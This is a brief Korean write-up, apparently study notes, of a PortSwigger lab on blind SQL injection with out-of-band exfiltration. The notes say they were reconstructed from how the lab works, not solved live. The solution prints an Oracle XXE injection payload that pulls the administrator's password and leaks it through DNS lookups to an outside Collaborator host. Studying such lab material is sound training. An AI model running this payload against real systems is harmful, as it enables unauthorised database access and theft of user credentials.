# Blind SQLi: OOB 데이터 유출

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

OOB 채널에 비밀번호 자체를 실어 보낸다.

## 풀이

외부 호스트의 **서브도메인**에 비밀번호를 넣어 DNS 조회가 그 값을 담게 한다.

```
xyz'||(SELECT extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-ID.oastify.com/"> %remote;]>'),'/l')
FROM dual)--
```

Collaborator 로그에 `s3cr3t....BURP-ID.oastify.com` 형태로 비밀번호가 찍힌다.

## 포인트

- 서브도메인에 들어갈 수 없는 문자가 있으면 유출이 깨질 수 있다. DNS 라벨 규칙(길이·허용문자)에 유의.
